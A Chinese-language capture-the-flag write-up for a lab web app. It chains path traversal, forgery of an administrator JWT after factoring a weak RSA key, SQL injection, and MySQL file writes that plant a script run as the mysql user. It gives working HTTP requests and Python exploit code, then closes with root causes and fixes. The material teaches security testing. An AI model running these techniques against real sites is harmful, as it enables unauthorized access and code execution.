# Yummy Web — Writeup

本题覆盖 Yummy 的完整 Web 攻击链：日历导出路径遍历、JWT 签名密钥恢复、管理员 SQL 注入，以及利用 MySQL 文件写入能力触发数据库服务身份执行维护脚本。整个过程通过 HTTP 请求与本地分析工具完成，不需要 SSH 或目标主机上的交互式 Shell。

## 1. 建立正常的预订与日历下载流程

将目标 IP 映射到 `yummy.trytopwn.test`。注册普通账户、登录并创建一条预订记录，然后从个人预订页面下载日历提醒。

先观察正常请求：

```http
GET /reminder/<appointment_id> HTTP/1.1
Host: yummy.trytopwn.test
Cookie: X-AUTH-Token=<customer-token>
```

服务器生成 ICS 文件后会返回重定向，Location 指向 `/export/<generated-filename>`。真正处理文件名并返回文件内容的是第二个请求。

## 2. 利用日历导出路径遍历读取服务器文件

在 Burp Suite Proxy 或 Repeater 中检查 `/export/` 请求。服务端将用户提供的文件名与进程级临时目录拼接，但没有规范化最终路径并确认它仍位于临时目录内。

因此，可以在导出请求的文件名中加入目录回退路径，读取临时目录之外的文件。例如，读取应用源代码：

```http
GET /export/../../../../../../opt/app/app.py HTTP/1.1
Host: yummy.trytopwn.test
Cookie: X-AUTH-Token=<customer-token>
```

继续检查 `/opt/app/config/signature.py`，了解 RSA 密钥生成方式。Web Flag 文件位于 `/opt/app/flags/web.txt`，可以通过相同的文件读取问题取得。

注意：导出处理函数会在请求完成后删除当前临时目录。每次读取文件前，都需要重新请求对应的 `/reminder/<appointment_id>` 生成 ICS 文件，再发送修改后的 `/export/` 请求。若 Burp 或客户端自动规范化路径，应保留原始请求路径，必要时对路径分隔符进行 URL 编码。

## 3. 分析 JWT 并恢复 RSA 签名密钥

登录响应会签发 `X-AUTH-Token`。解码 JWT 后可以看到：

- Header 声明使用 `RS256`。
- Payload 中的 `jwk.n` 暴露 RSA 公钥模数。
- `jwk.e` 保存公钥指数。

读取到的 `signature.py` 显示，RSA 模数中的一个素因子由很小的范围生成：`q = randprime(2**19, 2**20)`。这使得模数可以被实际分解，从而恢复私钥。

下面的代码展示核心计算过程。将 `token` 替换为当前登录会话的 JWT：

```python
import time
import jwt
import sympy
from Crypto.PublicKey import RSA

payload = jwt.decode(
    token,
    options={"verify_signature": False},
    algorithms=["RS256"],
)

n = int(payload["jwk"]["n"])
e = int(payload["jwk"].get("e", 65537))

factors = sympy.factorint(n)
primes = [
    int(prime)
    for prime, power in factors.items()
    if power == 1
]

q = next(prime for prime in primes if 2**19 <= prime < 2**20)
p = n // q
d = pow(e, -1, (p - 1) * (q - 1))

private_key = RSA.construct((n, e, d, p, q))

payload["role"] = "administrator"
payload["iat"] = int(time.time())
payload["exp"] = int(time.time()) + 3600

admin_token = jwt.encode(
    payload,
    private_key.export_key(),
    algorithm="RS256",
)
print(admin_token)
```

将伪造后的令牌作为 `X-AUTH-Token` Cookie 发送到 `/admindashboard`。确认页面返回真实的员工预订管理界面，而不是普通用户页面。

## 4. 利用管理员预订排序参数中的 SQL 注入

检查员工预订管理页面的排序功能。切换排序方向时，浏览器会向 `/admindashboard` 发送 GET 请求，排序参数名称为 `o`。

应用将该参数直接拼接到 SQL 的 `ORDER BY appointment_date` 后面。数据库连接同时启用了 `CLIENT.MULTI_STATEMENTS`，应用数据库账户拥有 MySQL 全局 `FILE` 权限，并允许在当前配置下使用 `SELECT ... INTO OUTFILE` 写入服务器文件。

因此，排序参数不仅影响排序，还可以在原查询之后执行额外 SQL 语句。

## 5. 通过 MySQL 文件写入触发服务端维护任务

数据库监控任务以 Linux 用户 `mysql` 运行，会检查 `/data/scripts/dbstatus.json`，并在条件满足时执行目录中版本号最新的 `fixer-v*` 脚本。该目录允许应用数据库账户通过 MySQL FILE 能力写入文件。

可以通过 SQL 注入写入状态文件和维护脚本。以下示例使用 Python 将脚本内容编码为十六进制，避免引号和换行破坏 SQL 字符串：

```python
import requests

fixer = """#!/bin/sh
set -e
/usr/bin/id -un > /tmp/yummy-mysql-user.txt
/bin/cat /var/lib/mysql/mysql.txt > /tmp/yummy-mysql-flag.txt
/bin/chmod 0644 /tmp/yummy-mysql-user.txt /tmp/yummy-mysql-flag.txt
"""

status_hex = b"ready".hex()
fixer_hex = fixer.encode("utf-8").hex()

order = (
    "DESC; "
    f"SELECT 0x{status_hex} INTO OUTFILE '/data/scripts/dbstatus.json'; "
    f"SELECT 0x{fixer_hex} INTO OUTFILE '/data/scripts/fixer-v99.sh';"
    "#"
)

response = requests.get(
    "http://yummy.trytopwn.test/admindashboard",
    params={"s": "", "o": order},
    cookies={"X-AUTH-Token": admin_token},
    timeout=20,
)
print(response.status_code)
```

这里写入的状态内容是 `ready`。数据库监控任务检测到 MySQL 正常运行且状态文件存在后，会清理状态文件并执行版本号最新的 fixer。脚本因此以 `mysql` 身份运行，将数据库目录中的 MySQL Flag 复制到临时输出文件。

这一步不是取得 SSH Shell，也不是依赖玩家登录 Linux；它是通过 Web SQL 注入触发的服务端任务执行。

## 6. 通过原有文件读取入口取回 MySQL Flag

等待数据库监控任务执行后，重新使用普通顾客会话，而不是管理员令牌。再次请求预订日历提醒以创建新的临时目录，然后通过同一个 `/export/` 路径遍历读取：

```http
GET /export/../../../../../../tmp/yummy-mysql-flag.txt HTTP/1.1
Host: yummy.trytopwn.test
Cookie: X-AUTH-Token=<customer-token>
```

响应正文即为维护脚本以 `mysql` 身份读取并写出的 Flag。提交该值，完成本题。

## 漏洞根因与修复

- **Path Traversal**：下载接口直接拼接用户可控文件名。应使用服务端生成的文件标识，并在规范化后校验最终路径位于允许目录内。
- **JWT 密钥强度不足**：RSA 模数含有可轻易分解的小素因子。应使用密码学安全的随机数生成器和足够强度的 RSA 密钥，避免公开私钥材料。
- **SQL Injection**：排序参数被直接拼入 SQL。排序字段和方向应通过明确的白名单映射，不应直接拼接用户输入。
- **MySQL FILE 权限过宽**：应用数据库账户不应拥有不必要的全局文件权限。应限制数据库账户权限，并配置合适的 `secure_file_priv`。
- **计划任务信任可写目录**：高权限服务身份不应执行低权限或数据库账户可写目录中的脚本。维护脚本目录应由可信管理员拥有并限制写权限。
